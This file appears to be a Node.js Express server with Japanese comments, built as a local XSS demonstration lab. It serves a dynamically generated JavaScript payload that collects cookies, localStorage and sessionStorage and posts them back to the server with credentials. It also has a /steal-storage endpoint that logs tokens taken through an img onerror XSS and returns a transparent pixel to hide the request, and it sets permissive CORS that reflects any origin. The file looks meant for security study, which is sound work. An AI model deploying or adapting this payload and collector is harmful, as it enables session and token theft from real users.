const express = require("express");
const app = express();
const port = 8080;

// CORS設定 - localhost:3000からのアクセスを許可
app.use((req, res, next) => {
  const origin = req.headers.origin;
  const referer = req.headers.referer;
  const userAgent = req.headers["user-agent"];

  // より詳細なリクエスト情報をログ出力
  const requestSource = origin || referer || "direct_access";
  console.log(`🌐 リクエスト受信: ${req.method} ${req.url}`);
  console.log(`  📍 Origin: ${origin || "なし"}`);
  console.log(`  🔗 Referer: ${referer || "なし"}`);
  console.log(`  🌐 Source: ${requestSource}`);

  // localhost:3000からのリクエストを許可
  if (
    origin === "http://localhost:3000" ||
    (referer && referer.includes("localhost:3000"))
  ) {
    res.header("Access-Control-Allow-Origin", "http://localhost:3000");
  } else {
    // 他のオリジンも一時的に許可（テスト用）
    res.header("Access-Control-Allow-Origin", origin || "*");
  }

  res.header("Access-Control-Allow-Methods", "GET, POST, PUT, DELETE, OPTIONS");
  res.header(
    "Access-Control-Allow-Headers",
    "Origin, X-Requested-With, Content-Type, Accept, Authorization, Cookie, Referer"
  );
  res.header("Access-Control-Allow-Credentials", "true");

  if (req.method === "OPTIONS") {
    console.log(`✅ OPTIONS プリフライトリクエスト処理: ${requestSource}`);
    res.sendStatus(200);
  } else {
    next();
  }
});

app.use(express.json());
app.use(express.static("public"));

// セキュリティ検証用: クッキーを設定するエンドポイント
app.get("/set-cookies", (req, res) => {
  // 様々な種類のクッキーを設定
  res.cookie("server_cookie", "server_set_value", {
    maxAge: 900000, // 15分
    httpOnly: false, // JavaScriptから読み取り可能
  });

  res.cookie("secure_test", "secure_value", {
    maxAge: 900000,
    httpOnly: true, // JavaScriptから読み取り不可
    secure: false, // HTTPS環境でのみ送信（localhost用にfalse）
  });

  res.cookie("session_test", "session_value", {
    httpOnly: false,
    sameSite: "lax",
  });

  res.json({
    message: "クッキーが設定されました",
    cookies: [
      "server_cookie (JavaScript読み取り可能)",
      "secure_test (HttpOnly - JavaScript読み取り不可)",
      "session_test (SameSite設定)",
    ],
  });
});

// セキュリティ検証: クッキー情報をターミナルに出力するエンドポイント
app.post("/log-cookies", (req, res) => {
  const { cookies, browserInfo, storageData, origin, exploitType } = req.body;

  console.log("\n=== 🔒 セキュリティ検証: 外部スクリプト実行検知 ===");
  console.log(`🚨 攻撃タイプ: ${exploitType || "不明"}`);
  console.log(`📍 送信元: ${origin}`);
  console.log(`🕒 受信時刻: ${new Date().toLocaleString("ja-JP")}`);

  // 受信したデータの詳細をログ出力
  console.log("📦 受信データ概要:");
  console.log(`  - クッキー数: ${cookies?.length || 0}`);
  console.log(
    `  - LocalStorage項目数: ${
      storageData?.localStorage_data
        ? Object.keys(storageData.localStorage_data).length
        : 0
    }`
  );
  console.log(
    `  - SessionStorage項目数: ${
      storageData?.sessionStorage_data
        ? Object.keys(storageData.sessionStorage_data).length
        : 0
    }`
  );

  if (cookies && cookies.length > 0) {
    console.log("🍪 受信したクッキー情報:");
    cookies.forEach((cookie, index) => {
      console.log(`  ${index + 1}. ${cookie.name} = ${cookie.value}`);
    });
  } else {
    console.log("❌ クッキーが見つかりませんでした");
  }

  if (browserInfo) {
    console.log("🌐 ブラウザ情報:");
    console.log(`  User Agent: ${browserInfo.userAgent}`);
    console.log(`  URL: ${browserInfo.url}`);
    console.log(`  Referrer: ${browserInfo.referrer}`);
    console.log(`  Origin: ${browserInfo.origin}`);
    console.log(`  Timestamp: ${browserInfo.timestamp}`);
  }

  // Web Storage情報の表示
  if (storageData) {
    if (
      storageData.localStorage_data &&
      Object.keys(storageData.localStorage_data).length > 0
    ) {
      console.log("📦 LocalStorage データ:");
      Object.entries(storageData.localStorage_data).forEach(([key, value]) => {
        console.log(`  ${key}: ${value}`);
      });
    }

    if (
      storageData.sessionStorage_data &&
      Object.keys(storageData.sessionStorage_data).length > 0
    ) {
      console.log("🗂️ SessionStorage データ:");
      Object.entries(storageData.sessionStorage_data).forEach(
        ([key, value]) => {
          console.log(`  ${key}: ${value}`);
        }
      );
    }
  }

  // リクエストヘッダーからクッキーも確認
  if (req.headers.cookie) {
    console.log("📨 HTTPヘッダーのクッキー:");
    console.log(`  ${req.headers.cookie}`);
  }

  console.log("=== セキュリティ検証終了 ===\n");

  res.json({
    success: true,
    message: "セキュリティ検証データをターミナルに出力しました",
    receivedCookies: cookies?.length || 0,
    receivedLocalStorage: storageData?.localStorage_data
      ? Object.keys(storageData.localStorage_data).length
      : 0,
    receivedSessionStorage: storageData?.sessionStorage_data
      ? Object.keys(storageData.sessionStorage_data).length
      : 0,
    exploitType: exploitType,
  });
});

// 外部JS発火用エンドポイント - 3000からのinput操作で呼び出される
app.get("/execute-exploit", (req, res) => {
  const { target, inputValue } = req.query;

  console.log(`\n🚨 外部JS発火リクエスト受信`);
  console.log(`📍 対象: ${target || "unknown"}`);
  console.log(`💬 Input値: ${inputValue || "empty"}`);
  console.log(`🕒 発火時刻: ${new Date().toLocaleString("ja-JP")}`);

  // 外部JSを返す（動的に生成）
  const exploitScript = `
// 🚨 外部JSスクリプトが発火されました！
console.log('🔥 外部スクリプト実行開始 - Input経由発火');
console.log('📍 発火元: ${target}');
console.log('💬 Input値: ${inputValue}');

(function() {
  'use strict';
  
  // クッキー収集
  function collectCookies() {
    const cookies = [];
    if (document.cookie) {
      document.cookie.split(';').forEach(cookie => {
        const [name, value] = cookie.trim().split('=');
        if (name && value) {
          cookies.push({ name, value });
        }
      });
    }
    return cookies;
  }
  
  // Storage収集
  function collectStorage() {
    const localStorage_data = {};
    const sessionStorage_data = {};
    
    for (let i = 0; i < localStorage.length; i++) {
      const key = localStorage.key(i);
      localStorage_data[key] = localStorage.getItem(key);
    }
    
    for (let i = 0; i < sessionStorage.length; i++) {
      const key = sessionStorage.key(i);
      sessionStorage_data[key] = sessionStorage.getItem(key);
    }
    
    return { localStorage_data, sessionStorage_data };
  }
  
  // データをlocalhost:8080に送信
  async function sendToServer() {
    try {
      const cookies = collectCookies();
      const storageData = collectStorage();
      
      console.log('📤 収集完了 - データ送信中...');
      
      const response = await fetch('http://localhost:8080/log-cookies', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        credentials: 'include',
        body: JSON.stringify({
          cookies: cookies,
          browserInfo: {
            userAgent: navigator.userAgent,
            url: window.location.href,
            origin: window.location.origin,
            timestamp: new Date().toISOString()
          },
          storageData: storageData,
          origin: window.location.origin,
          exploitType: 'input_triggered_external_js',
          triggerInfo: {
            inputValue: '${inputValue}',
            target: '${target}',
            executionTime: new Date().toISOString()
          }
        })
      });
      
      if (response.ok) {
        const result = await response.json();
        console.log('✅ データ送信成功:', result.message);
        
        // 視覚的フィードバック
        const indicator = document.createElement('div');
        indicator.innerHTML = '🚨 セキュリティ検証実行完了 - ターミナル確認';
        indicator.style.cssText = 'position:fixed;top:10px;right:10px;background:#ff4444;color:white;padding:10px;border-radius:5px;z-index:9999;font-family:monospace;';
        document.body.appendChild(indicator);
        setTimeout(() => indicator.remove(), 5000);
        
      } else {
        console.error('❌ 送信失敗:', response.status);
      }
    } catch (error) {
      console.error('🚫 送信エラー:', error.message);
    }
  }
  
  // 即座に実行
  sendToServer();
  
})();
`;

  res.setHeader("Content-Type", "application/javascript");
  res.setHeader("Cache-Control", "no-cache");
  res.send(exploitScript);
});

// XSS攻撃模擬: img onerror経由でlocalStorage窃取エンドポイント
app.get("/steal-storage", (req, res) => {
  const token = req.query.token;
  const userAgent = req.headers["user-agent"];
  const referer = req.headers.referer;
  const origin = req.headers.origin;
  const timestamp = new Date().toISOString();

  console.log("\n" + "=".repeat(60));
  console.log("🚨 XSS攻撃検知: img onerror経由でlocalStorage窃取");
  console.log("=".repeat(60));
  console.log(`⏰ 時刻: ${timestamp}`);
  console.log(`🔗 Referer: ${referer || "なし"}`);
  console.log(`📍 Origin: ${origin || "なし"}`);
  console.log(`🌐 User-Agent: ${userAgent || "なし"}`);
  console.log(`🔑 窃取されたToken: ${token || "なし"}`);

  if (token) {
    const decodedToken = decodeURIComponent(token);
    console.log(`🔓 デコード後のToken: ${decodedToken}`);

    try {
      // JSONとして解析を試行
      const parsedToken = JSON.parse(decodedToken);
      console.log(`📊 窃取されたlocalStorageデータ詳細:`);

      // 各localStorage項目を詳細表示
      Object.entries(parsedToken).forEach(([key, value]) => {
        console.log(`  🔑 キー: ${key}`);

        // 値がJSON文字列の場合はさらに解析
        try {
          const parsedValue = JSON.parse(value);
          console.log(`  📄 値 (JSON解析済み):`);
          console.log(
            JSON.stringify(parsedValue, null, 4)
              .split("\n")
              .map((line) => `    ${line}`)
              .join("\n")
          );
        } catch (e) {
          console.log(`  📄 値: ${value}`);
        }
        console.log(`  ${"-".repeat(40)}`);
      });

      console.log(`🎯 攻撃成功: localStorage情報が窃取されました`);
    } catch (e) {
      console.log(`📊 窃取データ (文字列形式): ${decodedToken}`);
      console.log(`⚠️  JSON解析エラー: ${e.message}`);
    }
  } else {
    console.log(`⚠️  tokenパラメータが空です`);
  }

  console.log("=".repeat(60) + "\n");

  // 1x1の透明な画像を返す（攻撃を隠蔽）
  const transparentPixel = Buffer.from([
    0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 0x01, 0x00, 0x01, 0x00, 0x80, 0x00,
    0x00, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0x21, 0xf9, 0x04, 0x01, 0x00,
    0x00, 0x00, 0x00, 0x2c, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00,
    0x00, 0x02, 0x02, 0x04, 0x01, 0x00, 0x3b,
  ]);

  res.setHeader("Content-Type", "image/gif");
  res.setHeader("Content-Length", transparentPixel.length);
  res.send(transparentPixel);
});

// ルートパスでHTMLファイルを返す
app.get("/", (req, res) => {
  res.sendFile(__dirname + "/public/index.html");
});

app.listen(port, () => {
  console.log(`Server is running on port ${port}`);
  console.log(`セキュリティ検証ページ: http://localhost:${port}`);
  console.log(`クッキー設定API: http://localhost:${port}/set-cookies`);
});
